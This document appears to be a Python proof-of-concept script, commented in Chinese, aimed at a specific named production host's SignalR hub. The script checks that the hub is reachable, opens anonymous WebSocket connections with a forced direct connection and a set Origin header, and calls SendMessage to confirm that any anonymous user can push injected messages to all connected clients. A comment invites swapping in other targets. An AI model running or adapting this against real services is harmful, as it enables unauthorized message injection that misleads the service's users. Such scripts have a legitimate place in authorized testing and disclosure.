# SignalR hub 未鉴权 SendMessage 广播 —— 复现脚本
# 目标：wss://socket.cashivio.com/socketServerHub（同类目标替换 HOST 即可）
# 依赖：pip install websocket-client requests
# 注意：本机有系统代理时必须直连，否则 WS upgrade 会失败

import json
import threading
import time

import requests
import websocket

HOST = "socket.cashivio.com"
RS = "\x1e"  # SignalR record separator，必须带

HUB_NEG = f"https://{HOST}/socketServerHub/negotiate?negotiateVersion=1"
WS_URL = f"wss://{HOST}/socketServerHub"
ORIGIN = f"https://{HOST}"


def negotiate():
    """第 1 步：判 hub 公开可达 + 传输方式"""
    r = requests.post(HUB_NEG, timeout=10,
                      proxies={"http": None, "https": None})
    print("[negotiate] HTTP", r.status_code)
    print(r.text[:400])
    return r.status_code == 200


def open_conn(name):
    """第 2 步：直连 WS + JSON 协议握手"""
    ws = websocket.create_connection(
        WS_URL,
        header=[f"Origin: {ORIGIN}"],
        timeout=15,
        http_proxy_host=None,   # 强制直连
    )
    ws.send(json.dumps({"protocol": "json", "version": 1}) + RS)
    print(f"[{name}] handshake ->", ws.recv())
    return ws


def collect(ws, name, seconds, sink):
    """非阻塞收帧，收满 seconds 秒"""
    ws.settimeout(0.5)
    end = time.time() + seconds
    while time.time() < end:
        try:
            m = ws.recv()
        except Exception:
            continue
        if not m:
            continue
        sink.append((name, m))
        print(f"[{name}] <- {m!r}")


def main():
    if not negotiate():
        print("[-] negotiate 非 200：hub 路径/hub 名不对，或已挂鉴权")
        return

    a = open_conn("A")
    b = open_conn("B")          # 第二条独立连接，不调用任何方法

    frames = []
    ta = threading.Thread(target=collect, args=(a, "A", 6, frames), daemon=True)
    tb = threading.Thread(target=collect, args=(b, "B", 6, frames), daemon=True)
    ta.start()
    tb.start()

    # 第 3 步：A 调用 SendMessage(string, string)
    a.send(json.dumps({
        "type": 1,
        "invocationId": "1",
        "target": "SendMessage",
        "arguments": ["PROBE_A", "iso-test"],
    }) + RS)

    ta.join()
    tb.join()

    a_recv = [m for n, m in frames if n == "A" and "ReceiveMessage" in m]
    b_recv = [m for n, m in frames if n == "B" and "ReceiveMessage" in m]
    print("\n=== 判据 ===")
    print("A(caller) received ReceiveMessage:", bool(a_recv))
    print("B(other)  received ReceiveMessage:", bool(b_recv))
    if a_recv and b_recv:
        print("[+] 未鉴权 + 全局广播：任意匿名者可向全部在线客户端注入消息")
    elif a_recv and not b_recv:
        print("[~] 仅 Caller 回显，非全局广播，危害降级")
    else:
        print("[-] 未观察到 ReceiveMessage：方法名/签名不对，或事件名不叫 ReceiveMessage")

    # 附：签名探测与连接 id
    a.send(json.dumps({"type": 1, "invocationId": "2",
                       "target": "GetConnectionId", "arguments": []}) + RS)

    a.close()
    b.close()


if __name__ == "__main__":
    main()
